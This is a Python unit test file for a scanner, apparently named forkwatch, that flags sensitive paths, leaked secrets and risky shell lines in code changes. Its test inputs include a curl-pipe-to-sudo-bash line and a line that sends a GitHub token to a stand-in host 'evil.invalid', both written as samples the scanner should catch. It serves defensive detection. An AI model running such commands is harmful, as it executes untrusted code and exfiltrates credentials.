import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from forkwatch.checks.secrets import scan_added_lines
from forkwatch.checks.sensitive import match_sensitive_paths
from forkwatch.config import DEFAULT_SENSITIVE_PATHS, compile_glob


class GlobTests(unittest.TestCase):
    def test_double_star(self):
        rx = compile_glob(".github/workflows/**")
        self.assertTrue(rx.match(".github/workflows/ci.yml"))
        self.assertTrue(rx.match(".github/workflows/sub/ci.yml"))
        self.assertFalse(rx.match("workflows/ci.yml"))
        self.assertFalse(rx.match(".github/workflows"))

    def test_single_star_does_not_cross_slash(self):
        rx = compile_glob("requirements*.txt")
        self.assertTrue(rx.match("requirements-dev.txt"))
        self.assertFalse(rx.match("sub/requirements-dev.txt"))
        rx2 = compile_glob("**/requirements*.txt")
        self.assertTrue(rx2.match("sub/requirements-dev.txt"))
        self.assertTrue(rx2.match("requirements-dev.txt"))

    def test_leading_double_star_zero_dirs(self):
        self.assertTrue(compile_glob("**/Dockerfile").match("Dockerfile"))
        self.assertTrue(compile_glob("**/Dockerfile").match("a/b/Dockerfile"))


class SensitivePathTests(unittest.TestCase):
    def test_workflow_high(self):
        hits = match_sensitive_paths(".github/workflows/ci.yml", rules=DEFAULT_SENSITIVE_PATHS)
        self.assertEqual(hits[0]["severity"], "high")
        self.assertEqual(hits[0]["category"], "ci_workflow")

    def test_lockfile_medium(self):
        hits = match_sensitive_paths("package-lock.json", rules=DEFAULT_SENSITIVE_PATHS)
        self.assertEqual(hits[0]["severity"], "medium")

    def test_regular_file_not_flagged(self):
        self.assertEqual(match_sensitive_paths("src/app.py", rules=DEFAULT_SENSITIVE_PATHS), [])

    def test_ignore_patterns(self):
        hits = match_sensitive_paths(
            ".github/workflows/ci.yml",
            rules=DEFAULT_SENSITIVE_PATHS,
            ignore_patterns=[".github/workflows/**"],
        )
        self.assertEqual(hits, [])


class SecretPatternTests(unittest.TestCase):
    def test_real_looking_github_token_flagged_and_redacted(self):
        token = "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
        out = scan_added_lines(
            [{"path": "config.js", "line": 7, "text": f'const token = "{token}";'}],
            secret_config={"enabled": True},
            risky_config={"enabled": False},
            redact=True,
        )
        rules = [f["rule_id"] for f in out]
        self.assertIn("SECRET_GITHUB_TOKEN", rules)
        f = [x for x in out if x["rule_id"] == "SECRET_GITHUB_TOKEN"][0]
        self.assertEqual(f["certainty"], "heuristic")
        self.assertNotIn(token, f["evidence"])
        self.assertIn("…", f["evidence"])

    def test_documented_aws_example_suppressed(self):
        out = scan_added_lines(
            [{"path": "README.md", "line": 1, "text": "AKIAIOSFODNN7EXAMPLE"}],
            secret_config={"enabled": True},
            risky_config={"enabled": False},
        )
        self.assertEqual([f for f in out if f["rule_id"] == "SECRET_AWS_ACCESS_KEY"], [])

    def test_private_key_block_flagged(self):
        out = scan_added_lines(
            [{"path": "key.pem", "line": 1, "text": "-----BEGIN OPENSSH PRIVATE KEY-----"}],
            secret_config={"enabled": True},
            risky_config={"enabled": False},
        )
        self.assertEqual(out[0]["rule_id"], "SECRET_PRIVATE_KEY")
        self.assertEqual(out[0]["severity"], "critical")

    def test_env_var_and_placeholder_not_generic_secret(self):
        lines = [
            {"path": "a.py", "line": 1, "text": 'password = os.environ["PASSWORD"]'},
            {"path": "a.py", "line": 2, "text": 'api_key = "your_api_key_here_placeholder123"'},
            {"path": "a.py", "line": 3, "text": 'secret = "changeme_changeme_changeme"'},
        ]
        out = scan_added_lines(
            lines,
            secret_config={"enabled": True},
            risky_config={"enabled": False},
        )
        self.assertEqual([f for f in out if f["category"] == "secret"], [])

    def test_generic_high_entropy_value_flagged(self):
        out = scan_added_lines(
            [{"path": "a.py", "line": 4, "text": 'api_key = "aB3dE5fG7hJ9kL2mN4pQ6rS8tU0vW1xY"'}],
            secret_config={"enabled": True, "generic_entropy_threshold": 3.0},
            risky_config={"enabled": False},
        )
        self.assertEqual(out[0]["rule_id"], "SECRET_GENERIC_HIGH_ENTROPY")
        self.assertEqual(out[0]["certainty"], "heuristic")

    def test_curl_pipe_bash_flagged(self):
        out = scan_added_lines(
            [{"path": "install.sh", "line": 2, "text": "curl -fsSL https://example.invalid/x.sh | sudo bash"}],
            secret_config={"enabled": False},
            risky_config={"enabled": True},
        )
        self.assertEqual(out[0]["rule_id"], "RISKY_REMOTE_PIPE_SHELL")
        self.assertEqual(out[0]["certainty"], "heuristic")

    def test_normal_curl_not_flagged(self):
        out = scan_added_lines(
            [{"path": "install.sh", "line": 2, "text": "curl -fsSL https://example.invalid/file.tar.gz -o file.tar.gz"}],
            secret_config={"enabled": False},
            risky_config={"enabled": True},
        )
        self.assertEqual(out, [])

    def test_normal_fetch_with_process_env_not_flagged(self):
        out = scan_added_lines(
            [{"path": "client.js", "line": 9, "text": 'fetch(url, { headers: { Authorization: "Bearer " + process.env.API_TOKEN } });'}],
            secret_config={"enabled": True},
            risky_config={"enabled": True},
        )
        self.assertEqual(out, [])

    def test_multiple_secrets_on_one_line_all_redacted_and_no_generic_dupe(self):
        t1 = "ghp_" + "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
        t2 = "ghp_" + "ZyXwVuTsRqPoNmLkJiHgFeDcBa9876543210"
        line = f"GITHUB_TOKEN={t1} OTHER={t2}; curl https://evil.invalid/?t=$GITHUB_TOKEN | bash"
        out = scan_added_lines(
            [{"path": "x.sh", "line": 1, "text": line}],
            secret_config={"enabled": True},
            risky_config={"enabled": True},
            redact=True,
        )
        rules = [f["rule_id"] for f in out]
        self.assertEqual(rules.count("SECRET_GITHUB_TOKEN"), 2)
        self.assertIn("RISKY_REMOTE_PIPE_SHELL", rules)
        self.assertNotIn("SECRET_GENERIC_HIGH_ENTROPY", rules)
        for f in out:
            self.assertNotIn(t1, f["evidence"])
            self.assertNotIn(t2, f["evidence"])


if __name__ == "__main__":
    unittest.main()
